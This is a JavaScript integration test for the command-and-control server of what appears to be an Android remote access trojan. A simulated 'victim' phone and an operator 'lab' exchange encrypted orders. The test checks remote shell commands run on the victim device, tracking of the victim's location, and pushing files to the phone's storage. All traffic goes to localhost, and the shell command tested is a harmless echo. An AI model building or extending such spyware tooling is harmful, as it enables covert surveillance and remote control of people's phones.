// Integration test: simulates an Android victim + a web lab against server.js
const ioClient = require('socket.io-client');
const C = require('./crypto');
const URL = 'http://localhost:43210';

const phone = ioClient(URL + '/?model=Pixel%207&manf=Google&release=13&id=DEV123', {
    transports: ['websocket'], reconnection: false
});
const lab = ioClient(URL + '/?role=lab&token=testtok', { transports: ['websocket'], reconnection: false });

let failures = 0;
function ok(name, cond) { console.log((cond ? '✅' : '❌') + ' ' + name); if (!cond) failures++; }

phone.on('connect', () => {
    console.log('phone connected');
    let shellChecked = false, uploadSeen = false;
    lab.on('victims', (list) => {
        if (shellChecked) return;
        shellChecked = true;
        ok('lab sees victim', list.length === 1 && list[0].id === 'DEV123' && list[0].model === 'Pixel 7');

        // --- test encrypted shell order (feature 9) ---
        lab.emit('order', { to: 'DEV123', payload: { order: 'x0000sh', cmd: 'echo hello' } });
    });

    phone.on('order', (msg) => {
        const data = JSON.parse(C.dec(msg.d));
        if (data.order === 'x0000fm' && data.extra === 'up') {
            uploadSeen = true;
            ok('phone got encrypted upload order', data.name === 'note.txt' && data.path === '/storage/emulated/0/Download');
            return;
        }
        ok('phone got encrypted order', data.order === 'x0000sh' && data.cmd === 'echo hello');
        // reply like the client would
        phone.emit('x0000sh', C.enc(JSON.stringify({ ok: true, code: 0, out: 'hello\n', err: '' })));
    });

    lab.on('x0000sh', (data) => {
        if (!data.out) return;
        ok('lab got decrypted shell response', data.out === 'hello\n');

        // --- test track point (feature 6) ---
        phone.emit('x0000lm', C.enc(JSON.stringify({ track: true, enable: true, lat: 48.85, lng: 2.35, acc: 10, time: Date.now() })));
    });

    // --- test upload API (feature 10) ---
    setTimeout(() => {
        const fetch = global.fetch;
        const form = new FormData();
        form.append('file', new Blob(['test file content']), 'note.txt');
        form.append('path', '/storage/emulated/0/Download');
        fetch(URL + '/api/upload/DEV123', { method: 'POST', body: form })
            .then(r => r.json())
            .then(j => {
                ok('upload API accepted', j.ok === true && j.sent === 'note.txt');
                setTimeout(() => {
                    // track history check
                    fetch(URL + '/api/track/DEV123').then(r => r.json()).then(pts => {
                        ok('track point stored', pts.length >= 1 && pts[0].lat === 48.85);
                        ok('upload reached phone', uploadSeen);
                        console.log(failures === 0 ? '\n🎉 ALL TESTS PASSED' : `\n${failures} FAILURE(S)`);
                        process.exit(failures === 0 ? 0 : 1);
                    });
                }, 500);
            });
    }, 800);
});

phone.on('connect_error', (e) => { console.log('phone connect error', e.message); process.exit(1); });
lab.on('auth_error', (e) => { console.log('❌ lab auth error:', e); process.exit(1); });
setTimeout(() => { console.log('TIMEOUT'); process.exit(1); }, 8000);